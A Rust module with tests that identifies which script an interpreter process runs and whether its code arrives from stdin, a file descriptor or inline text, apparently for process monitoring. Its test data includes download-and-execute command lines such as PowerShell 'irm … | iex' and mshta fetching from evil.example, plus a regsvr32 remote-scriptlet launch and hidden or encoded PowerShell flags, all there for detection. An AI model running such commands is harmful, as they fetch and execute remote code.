//! What an interpreter runs: `python3 agent.py` is `agent.py`, for whoever wants to know which program goes to the Internet, or listens to the keyboard.

#[cfg(unix)]
use std::path::{Component, Path, PathBuf};

/// How an interpreter reads its arguments, until its script.
struct Habits {
    /// These are the program itself, or lead to one that is not a file: no script follows.
    inline: &'static [&'static str],
    /// These take the next argument.
    takes_one: &'static [&'static str],
    /// The script comes after this word, or right away without it.
    verb: &'static [&'static str],
    /// These lead to the script. If there are any, what comes without them is no file.
    leads: &'static [&'static str],
    /// How it reads letters that come together, as `-lc`.
    letters: Letters,
}

/// Options of one letter, which some take together: `bash -lc x` is `bash -l -c x`.
struct Letters {
    /// As `inline`.
    inline: &'static str,
    /// These take what is left of the word, or the next one after nothing.
    takes_one: &'static str,
    /// These take what is left of the word, even nothing.
    takes_the_rest: &'static str,
}

/// They are not read together.
const APART: Letters = Letters {
    inline: "",
    takes_one: "",
    takes_the_rest: "",
};

/// What an option of an interpreter leads to.
enum Leads {
    /// The program itself, or one that is not a file: by this letter.
    Inline(char),
    /// The next argument is for this option.
    OneMore,
    /// Nothing.
    Nowhere,
}

impl Letters {
    /// What `-lc` leads to.
    fn lead(&self, arg: &str) -> Leads {
        let mut letters = arg[1..].chars();
        while let Some(letter) = letters.next() {
            if self.inline.contains(letter) {
                return Leads::Inline(letter);
            }
            if self.takes_one.contains(letter) && letters.as_str().is_empty() {
                return Leads::OneMore;
            }
            if self.takes_one.contains(letter) || self.takes_the_rest.contains(letter) {
                break;
            }
        }
        Leads::Nowhere
    }
}

const PYTHON: Habits = Habits {
    inline: &["-c", "-m"],
    takes_one: &["-W", "-X", "--check-hash-based-pycs"],
    verb: &[],
    leads: &[],
    letters: Letters {
        inline: "cm",
        takes_one: "WX",
        takes_the_rest: "",
    },
};
const NODE: Habits = Habits {
    inline: &["-e", "--eval", "-p", "--print", "-pe"],
    takes_one: &[
        "-r",
        "--require",
        "--import",
        "--loader",
        "--experimental-loader",
        "-C",
        "--conditions",
        "--env-file",
        "--env-file-if-exists",
        "--title",
        "--watch-path",
    ],
    verb: &["run"],
    leads: &[],
    letters: APART,
};
const PERL: Habits = Habits {
    inline: &["-e", "-E"],
    takes_one: &["-I", "-C"],
    verb: &[],
    leads: &[],
    letters: Letters {
        inline: "eE",
        takes_one: "I",
        // `-Mstrict`, `-i.bak`, `-F:`, and `-rset` of Ruby.
        takes_the_rest: "MmiFCDxrK",
    },
};
const PHP: Habits = Habits {
    inline: &["-r", "-S"],
    takes_one: &["-c", "-d", "-z"],
    verb: &[],
    leads: &[],
    letters: APART,
};
const SHELL: Habits = Habits {
    inline: &["-c", "-s"],
    takes_one: &["-o", "-O", "+O", "--rcfile", "--init-file"],
    verb: &[],
    leads: &[],
    letters: Letters {
        inline: "cs",
        takes_one: "oO",
        takes_the_rest: "",
    },
};
/// `wscript`, `cscript` and `mshta`, whose options start with `/`.
const WINDOWS_HOST: Habits = Habits {
    inline: &[],
    takes_one: &[],
    verb: &[],
    leads: &[],
    letters: APART,
};
const JAVA: Habits = Habits {
    inline: &["-m", "--module"],
    takes_one: &[
        "-cp",
        "-classpath",
        "--class-path",
        "-p",
        "--module-path",
        "--add-modules",
    ],
    verb: &[],
    leads: &["-jar"],
    letters: APART,
};

/// The name of the program at `exe`: `python` for `/usr/bin/python3.14`, and for `C:\Python314\python.exe`.
fn name(exe: &str) -> String {
    let is_of_windows = is_of_windows(exe);
    let name = exe.rsplit(if is_of_windows { '\\' } else { '/' }).next();
    let mut name = name.unwrap_or(exe).to_owned();
    if is_of_windows {
        name.make_ascii_lowercase();
    }
    // On Linux too: npm installs Bun as `bun.exe` everywhere.
    if let Some(stem) = name.strip_suffix(".exe") {
        name.truncate(stem.len());
    }
    // `python3.14`, `perl5.40`, `php8`, and `node-22`, which is what Fedora calls Node.js.
    let end = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    let end = match end.strip_suffix('-') {
        Some(stem) if end.len() < name.len() => stem,
        _ => end,
    };
    if end.len() < 2 || matches!(&*name, "rundll32" | "regsvr32") {
        return name;
    }
    end.to_owned()
}

/// Whether it is a path of Windows, with its disk.
fn is_of_windows(path: &str) -> bool {
    matches!(path.as_bytes(), [letter, b':', b'\\' | b'/', ..] if letter.is_ascii_alphabetic())
}

/// Whether the program at `exe` runs what others wrote: it says nothing of what is done.
#[must_use]
pub fn is_interpreter(exe: &str) -> bool {
    let name = name(exe);
    habits(&name).is_some() || matches!(&*name, "powershell" | "pwsh" | "rundll32" | "regsvr32")
}

/// Whether the programs at `one` and `other` are the same interpreter in the same folder, whatever its version: `python3.14` and `python3.15`.
#[must_use]
pub fn is_same_interpreter(one: &str, other: &str) -> bool {
    let folder = |exe: &str| {
        let end = exe.len() - exe.rsplit(['/', '\\']).next().unwrap_or_default().len();
        exe[..end].to_ascii_lowercase()
    };
    is_interpreter(one)
        && name(one) == name(other)
        && (folder(one) == folder(other))
        && (is_of_windows(one) || one[..folder(one).len()] == other[..folder(other).len()])
}

/// Whether the program at `exe` is a PowerShell.
#[must_use]
pub fn is_powershell(exe: &str) -> bool {
    matches!(&*name(exe), "powershell" | "pwsh")
}

/// The habits of the interpreter called `name`; `None` if it is another program.
fn habits(name: &str) -> Option<&'static Habits> {
    Some(match name {
        "python" | "pythonw" | "py" | "pypy" => &PYTHON,
        "node" | "nodejs" | "deno" | "bun" => &NODE,
        "perl" | "ruby" | "lua" | "luajit" => &PERL,
        "php" => &PHP,
        "bash" | "sh" | "dash" | "zsh" | "ksh" => &SHELL,
        "java" | "javaw" => &JAVA,
        "wscript" | "cscript" | "mshta" => &WINDOWS_HOST,
        _ => return None,
    })
}

/// The script among the arguments `args` of the program `exe`, as it was typed; `None` if there is none, or if `exe` is no interpreter.
///
/// `args` is what the process says: whoever starts it can lie to an interpreter only by making it run something else.
#[must_use]
pub fn typed<'a>(exe: &str, args: &'a [String]) -> Option<&'a str> {
    let name = name(exe);
    match &*name {
        "powershell" | "pwsh" => return of_powershell(&name, args.get(1..)?),
        "rundll32" | "regsvr32" => return library(args.get(1..)?),
        _ => {}
    }
    let habits = habits(&name)?;
    let mut rest = args.iter().skip(1).map(String::as_str);
    let mut said_verb = false;
    while let Some(arg) = rest.next() {
        if arg == "--" || habits.leads.contains(&arg) {
            return rest.next();
        }
        if habits.inline.contains(&arg) {
            return None;
        }
        if habits.takes_one.contains(&arg) {
            rest.next();
        } else if std::ptr::eq(habits, &WINDOWS_HOST) && arg.starts_with('/') {
            // `//B`, `//E:jscript`.
        } else if arg.starts_with("--") {
            // Another option.
        } else if arg.starts_with('-') && arg.len() > 1 {
            match habits.letters.lead(arg) {
                Leads::Inline(_) => return None,
                Leads::OneMore => {
                    rest.next();
                }
                Leads::Nowhere => {}
            }
        } else if !said_verb && habits.verb.contains(&arg) {
            said_verb = true;
        } else {
            // The name of a class of Java, or `-` for what is typed.
            let is_file = habits.leads.is_empty() && arg != "-" && !is_address(arg);
            return is_file.then_some(arg);
        }
    }
    None
}

/// Where an interpreter takes its program from, when it is no file of a folder.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Fed<'a> {
    /// What comes on its input: `curl … | sh`.
    Input,
    /// A file that is open already, by its number: `sh <(curl …)` is `sh /dev/fd/63`.
    Open(u32),
    /// The text that it was given: `sh -c "$(curl …)"`.
    Text(&'a str),
}

/// Where the interpreter `exe` of Linux takes its program from, by its arguments; `None` if from a file, or if it is no interpreter.
#[must_use]
pub fn fed<'a>(exe: &str, args: &'a [String]) -> Option<Fed<'a>> {
    let name = name(exe);
    let habits = habits(&name).filter(|habits| habits.leads.is_empty())?;
    let is_shell = std::ptr::eq(habits, &SHELL);
    let mut rest = args.iter().skip(1).map(String::as_str);
    let inline = |letter: char, next: Option<&'a str>| match letter {
        's' if is_shell => Some(Fed::Input),
        // A module, or a folder to serve.
        'm' | 'S' => None,
        _ => next.map(Fed::Text),
    };
    while let Some(arg) = rest.next() {
        if habits.inline.contains(&arg) {
            let letter = arg.trim_start_matches('-').chars().next()?;
            return inline(letter, rest.next());
        }
        if habits.takes_one.contains(&arg) {
            rest.next();
        } else if arg == "-" || arg == "--" {
            // For a shell, only that no option follows.
            return match rest.next() {
                Some(file) if is_shell || arg == "--" => open(file),
                _ => Some(Fed::Input),
            };
        } else if arg.starts_with('-') && !arg.starts_with("--") {
            match habits.letters.lead(arg) {
                Leads::Inline(letter) => return inline(letter, rest.next()),
                Leads::OneMore => {
                    rest.next();
                }
                Leads::Nowhere => {}
            }
        } else if !arg.starts_with("--") && !arg.starts_with('+') {
            return open(arg);
        }
    }
    Some(Fed::Input)
}

/// `/dev/fd/63`; `None` for a file of a folder.
fn open(file: &str) -> Option<Fed<'static>> {
    if file == "/dev/stdin" {
        return Some(Fed::Input);
    }
    let number = ["/dev/fd/", "/proc/self/fd/"]
        .iter()
        .find_map(|folder| file.strip_prefix(folder))?;
    match number.parse().ok()? {
        0 => Some(Fed::Input),
        number => Some(Fed::Open(number)),
    }
}

/// Whether it is the address of a page, or the page itself, as `mshta` takes both: `https://…`, `javascript:…`.
fn is_address(arg: &str) -> bool {
    let kind = arg.split_once(':').map(|(kind, _)| kind);
    // One letter is a disk.
    kind.is_some_and(|kind| kind.len() > 1 && kind.bytes().all(|b| b.is_ascii_alphabetic()))
}

/// The script among the arguments of PowerShell, which takes the start of a word for the word: `-f` is `-File`.
fn of_powershell<'a>(name: &str, args: &'a [String]) -> Option<&'a str> {
    let mut rest = args.iter().map(String::as_str);
    while let Some(arg) = rest.next() {
        let Some(option) = arg.strip_prefix(['-', '/', '\u{2013}', '\u{2014}', '\u{2015}']) else {
            // The new one takes a file there, and the old one a command.
            if name == "pwsh" {
                return Some(arg);
            }
            return std::iter::once(arg).chain(rest).find_map(run_by);
        };
        let option = option.to_ascii_lowercase();
        let is = |word: &str| !option.is_empty() && word.starts_with(&option);
        if is("file") {
            return rest.next().filter(|file| *file != "-");
        }
        if is("command") {
            return rest.find_map(run_by);
        }
        if is("encodedcommand") || option == "ec" {
            return None;
        }
        if matches!(&*option, "ep" | "wd" | "of" | "if")
            || [
                "executionpolicy",
                "windowstyle",
                "version",
                "workingdirectory",
                "inputformat",
                "outputformat",
            ]
            .into_iter()
            .chain([
                "psconsolefile",
                "configurationname",
                "custompipename",
                "settingsfile",
            ])
            .any(is)
        {
            rest.next();
        }
    }
    None
}

/// The script that a part of a command runs, as the menu of a file does: `& 'C:\x y\a.ps1'`.
fn run_by(command: &str) -> Option<&str> {
    let end = command.to_ascii_lowercase().find(".ps1")? + 4;
    let before = command.get(..end)?;
    let quote = |c: char| matches!(c, '\'' | '"');
    let start = if command[end..].starts_with(quote) {
        before.rfind(quote)
    } else {
        before.rfind(|c: char| c.is_whitespace() || quote(c) || matches!(c, '&' | ';' | '(' | '{'))
    };
    let script = &before[start.map_or(0, |at| at + 1)..];
    (!is_address(script)).then_some(script)
}

/// The library that these arguments of `rundll32` or `regsvr32` run: `C:\x.dll,Start`.
fn library(args: &[String]) -> Option<&str> {
    let is_option = |arg: &&String| arg.starts_with(['/', '-']);
    let library = args.iter().find(|arg| !is_option(arg))?.split(',').next()?;
    (!library.is_empty() && !is_address(library)).then_some(library)
}

/// As [`typed`], on Windows, without what goes up, and with its own separators: `C:/x/../y` is `C:\y`. As it is if its folder is not said.
#[must_use]
pub fn typed_on_windows(exe: &str, args: &[String]) -> Option<String> {
    let typed = typed(exe, args)?;
    // The shells that come with Git write `C:\x` as `/c/x`. No other program does, not even the shell of Windows itself.
    let is_shell = matches!(&*name(exe), "bash" | "sh" | "dash" | "zsh");
    let is_of_git = is_shell && !exe.to_ascii_lowercase().starts_with(r"c:\windows\");
    let path = match typed.as_bytes() {
        [b'/', letter, b'/', ..] if is_of_git && letter.is_ascii_alphabetic() => {
            format!(
                "{}:{}",
                char::from(*letter).to_ascii_uppercase(),
                &typed[2..]
            )
        }
        _ => typed.to_owned(),
    };
    Some(placed_on_windows(&path))
}

/// `path`, typed on Windows, without what goes up, and with its own separators: `C:/x/../y` is `C:\y`. As it is if its folder is not said, which nothing
/// tells afterwards.
#[must_use]
fn placed_on_windows(path: &str) -> String {
    let path = path.strip_prefix(r"\\?\").unwrap_or(path);
    let (disk, rest) = match path.split_at_checked(3) {
        Some((disk, rest)) if is_of_windows(path) => (disk, rest),
        _ => return path.to_owned(),
    };
    let mut parts = Vec::new();
    for part in rest.split(['\\', '/']) {
        match part {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            part => parts.push(part),
        }
    }
    format!("{}\\{}", &disk[..2], parts.join("\\"))
}

/// `path` from the root, seen from `folder()`, and without what goes up: `/usr/../tmp/x` is in `/tmp`. As it is if that folder is not known any more.
#[cfg(unix)]
#[must_use]
pub fn placed(path: &str, folder: impl Fn() -> Option<PathBuf>) -> PathBuf {
    let path = Path::new(path);
    let whole = if path.is_absolute() {
        path.to_owned()
    } else {
        match folder() {
            Some(folder) => folder.join(path),
            None => return path.to_owned(),
        }
    };
    let mut placed = PathBuf::new();
    for part in whole.components() {
        match part {
            Component::ParentDir => {
                placed.pop();
            }
            Component::CurDir => {}
            part => placed.push(part),
        }
    }
    placed
}

/// Most bytes read of the arguments of a process.
#[cfg(unix)]
const MOST_ARGS: usize = 4096;

/// The script that the process `pid` runs with the interpreter `exe`, by the arguments that it says it has now; `None` if it is another program, or runs none.
#[cfg(unix)]
#[must_use]
pub fn of_process(pid: u32, exe: &str) -> Option<PathBuf> {
    if !is_interpreter(exe) {
        return None;
    }
    let mut bytes = std::fs::read(format!("/proc/{pid}/cmdline")).ok()?;
    bytes.truncate(MOST_ARGS);
    let args: Vec<String> = bytes
        .split(|byte| *byte == 0)
        .map(|arg| String::from_utf8_lossy(arg).into_owned())
        .collect();
    let folder = || std::fs::read_link(format!("/proc/{pid}/cwd")).ok();
    Some(placed(typed(exe, &args)?, folder))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_script_is_found_among_the_arguments() {
        for (command, expected) in [
            ("/usr/bin/python3.14 agent.py --fast", Some("agent.py")),
            (
                "/usr/bin/python3 -u -W ignore /x/agent.py",
                Some("/x/agent.py"),
            ),
            ("/usr/bin/python3 -c import_x agent.py", None),
            ("/usr/bin/python3 -m http.server", None),
            ("/usr/bin/python3 -", None),
            ("/usr/bin/python3", None),
            (
                "/home/al/.nvm/v22/bin/node --require a.js b.js",
                Some("b.js"),
            ),
            ("/usr/bin/node -e code b.js", None),
            // As Fedora calls it.
            (
                "/usr/bin/node-22 --max-old-space-size=3963 /usr/local/bin/gemini -p hi",
                Some("/usr/local/bin/gemini"),
            ),
            ("/home/al/.deno/bin/deno run -A x.ts", Some("x.ts")),
            (
                "/home/al/.npm-global/lib/node_modules/bun/bin/bun.exe run x.ts",
                Some("x.ts"),
            ),
            ("/usr/bin/perl -w x.pl", Some("x.pl")),
            ("/usr/bin/bash -x x.sh", Some("x.sh")),
            ("/usr/bin/bash -c x", None),
            ("/usr/bin/bash -- -x.sh", Some("-x.sh")),
            // As coding assistants and GitHub Actions call it.
            ("/usr/bin/bash -lc /p/.github/x", None),
            (
                "/usr/bin/bash --noprofile --norc -eo pipefail x.sh",
                Some("x.sh"),
            ),
            ("/usr/bin/python3 -Ic code x.py", None),
            ("/usr/bin/python3 -Wignore -BX dev x.py", Some("x.py")),
            ("/usr/bin/perl -lane code x.pl", None),
            ("/usr/bin/perl -Mre -i.bake x.pl", Some("x.pl")),
            ("/usr/bin/ruby -rdate x.rb", Some("x.rb")),
            ("/usr/bin/node --env-file .env x.js", Some("x.js")),
            (
                "/usr/lib/jvm/21/bin/java -Xmx2G -cp a.jar -jar b.jar",
                Some("b.jar"),
            ),
            ("/usr/bin/java -cp a.jar Main x", None),
            // Not interpreters.
            ("/usr/bin/cat x.py", None),
            ("/usr/bin/pythonic x.py", None),
        ] {
            let args: Vec<String> = command.split(' ').map(str::to_owned).collect();
            assert_eq!(typed(&args[0], &args), expected, "{command}");
        }
    }

    #[test]
    fn the_script_is_found_on_windows() {
        const SHELL: &str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        const HOST: &str = r"C:\Windows\System32\wscript.exe";
        for (exe, args, expected) in [
            (
                r"C:\Python314\python.exe",
                &["-u", r"C:\x\a.py"][..],
                Some(r"C:\x\a.py"),
            ),
            (
                r"C:\Program Files\Python\PythonW.EXE",
                &["a.pyw"],
                Some("a.pyw"),
            ),
            (r"C:\Program Files\nodejs\node.exe", &["-e", "1"], None),
            (
                r"C:\x\javaw.exe",
                &["-jar", r"C:\x\a.jar"],
                Some(r"C:\x\a.jar"),
            ),
            (
                HOST,
                &["//B", "//E:jscript", r"C:\x\a.txt", "/arg"],
                Some(r"C:\x\a.txt"),
            ),
            (
                r"C:\Windows\SysWOW64\mshta.exe",
                &[r"C:\x\a.hta"],
                Some(r"C:\x\a.hta"),
            ),
            (
                r"C:\Windows\SysWOW64\mshta.exe",
                &["https://evil.example/a.hta"],
                None,
            ),
            (r"C:\Windows\SysWOW64\mshta.exe", &["javascript:x()"], None),
            (
                r"C:\Windows\System32\rundll32.exe",
                &[r"C:\x\a.dll,Start", "1"],
                Some(r"C:\x\a.dll"),
            ),
            (
                r"C:\Windows\System32\rundll32.exe",
                &["javascript:x()"],
                None,
            ),
            (
                r"C:\Windows\System32\regsvr32.exe",
                &["/s", "/u", "/i:http://x/a", "scrobj.dll"],
                Some("scrobj.dll"),
            ),
            (
                SHELL,
                &["-NoProfile", "-ep", "Bypass", "-File", r"C:\x\a.ps1", "-x"],
                Some(r"C:\x\a.ps1"),
            ),
            (SHELL, &["-w", "hidden", "/f", "a.ps1"], Some("a.ps1")),
            (
                SHELL,
                &["-Command", r"if (1) { }; & 'C:\x y\a.PS1'"],
                Some(r"C:\x y\a.PS1"),
            ),
            (
                SHELL,
                &["-c", "&", r"C:\x\a.ps1", "-v"],
                Some(r"C:\x\a.ps1"),
            ),
            (SHELL, &[r".\a.ps1"], Some(r".\a.ps1")),
            (SHELL, &["-c", "irm https://evil.example/a.ps1 | iex"], None),
            (SHELL, &["-enc", "YQAuAHAAcwAxAA=="], None),
            (SHELL, &["-Command", "-"], None),
            (SHELL, &["Get-Date"], None),
            (SHELL, &["-NoExit"], None),
            (
                r"C:\Program Files\PowerShell\7\pwsh.exe",
                &["-NoLogo", "a.ps1"],
                Some("a.ps1"),
            ),
            ("/usr/bin/pwsh", &["-File", "/x/a.ps1"], Some("/x/a.ps1")),
            (r"C:\Windows\System32\cmd.exe", &["/c", "a.bat"], None),
            (r"C:\x\a.exe", &["b.py"], None),
        ] {
            let all: Vec<String> = [exe]
                .iter()
                .chain(args)
                .map(|one| (*one).to_owned())
                .collect();
            assert_eq!(typed(exe, &all), expected, "{exe} {args:?}");
        }
        assert!(is_powershell(SHELL) && !is_powershell(HOST));
    }

    #[test]
    fn a_script_of_windows_is_where_it_really_is() {
        for (path, expected) in [
            (r"C:\x\a.py", r"C:\x\a.py"),
            ("c:/x/./b/../a.py", r"c:\x\a.py"),
            (r"C:\..\..\a", r"C:\a"),
            (r"\\?\C:\x\a", r"C:\x\a"),
            // Nothing says where it is.
            (r"b\..\a.py", r"b\..\a.py"),
            (r"\\server\x\a.ps1", r"\\server\x\a.ps1"),
            ("é", "é"),
        ] {
            assert_eq!(placed_on_windows(path), expected);
        }
        let typed = |exe: &str, script: &str| {
            typed_on_windows(exe, &[exe.to_owned(), script.to_owned()]).unwrap()
        };
        let script = "/c/Users/al/.claude/bar.sh";
        assert_eq!(
            typed(r"C:\Program Files\Git\usr\bin\bash.exe", script),
            r"C:\Users\al\.claude\bar.sh"
        );
        // For these, it is a folder called `c`.
        for exe in [r"C:\Windows\System32\bash.exe", r"C:\x\python.exe"] {
            assert_eq!(typed(exe, script), script);
        }
    }

    #[test]
    fn an_interpreter_is_the_same_after_an_update_and_not_elsewhere() {
        for (one, other, same) in [
            ("/usr/bin/python3.14", "/usr/bin/python3.15", true),
            ("/usr/bin/python3.14", "/tmp/python3.14", false),
            ("/usr/bin/python3", "/usr/bin/perl", false),
            ("/usr/bin/zoom1", "/usr/bin/zoom2", false),
            ("/opt/A/node", "/opt/a/node", false),
            (r"C:\Python314\python.exe", r"c:\python314\Python.exe", true),
            (
                r"C:\Python314\python.exe",
                r"C:\Python315\python.exe",
                false,
            ),
        ] {
            assert_eq!(is_same_interpreter(one, other), same, "{one} {other}");
        }
        assert!(
            is_interpreter("/usr/bin/bash") && is_interpreter(r"C:\Windows\System32\rundll32.exe")
        );
        assert!(!is_interpreter("/usr/bin/keyd"));
        assert!(is_interpreter("/usr/bin/node-22") && !is_interpreter("/usr/bin/node-"));
    }

    #[test]
    fn what_feeds_an_interpreter_is_known() {
        let fed = |line: &str| {
            let args: Vec<String> = line.split(' ').map(str::to_owned).collect();
            let args = Box::leak(args.into_boxed_slice());
            fed(&format!("/usr/bin/{}", args[0]), args)
        };
        for line in [
            "bash",
            "sh -s",
            "bash -s -- --yes",
            "bash -",
            "bash -e -x",
            "bash /dev/stdin --yes",
            "python3 -",
            "python3.15",
            "node -",
            "perl",
            "bash -ls x",
            "bash -o pipefail",
        ] {
            assert_eq!(fed(line), Some(Fed::Input), "{line}");
        }
        for line in ["bash /dev/fd/63", "zsh -e /proc/self/fd/63 --yes"] {
            assert_eq!(fed(line), Some(Fed::Open(63)), "{line}");
        }
        for line in [
            "bash -c x y",
            "sh -lc x",
            "python3 -c x",
            "node --eval x",
            "perl -ne x",
        ] {
            assert_eq!(fed(line), Some(Fed::Text("x")), "{line}");
        }
        for line in [
            "bash x.sh",
            "bash - x.sh",
            "bash -- x.sh",
            "python3 -m http.server",
            "python3 -W ignore x.py",
            "php -S localhost:8000",
            "java -version",
            "ls",
            "bash -c",
        ] {
            assert_eq!(fed(line), None, "{line}");
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_script_is_where_it_really_is() {
        let folder = || Some(PathBuf::from("/home/al/x"));
        for (path, expected) in [
            ("agent.py", "/home/al/x/agent.py"),
            ("./agent.py", "/home/al/x/agent.py"),
            ("../agent.py", "/home/al/agent.py"),
            ("/usr/../tmp/./a", "/tmp/a"),
            ("/../../a", "/a"),
        ] {
            assert_eq!(placed(path, folder), Path::new(expected));
        }
        assert_eq!(placed("a.py", || None), Path::new("a.py"));
    }
}
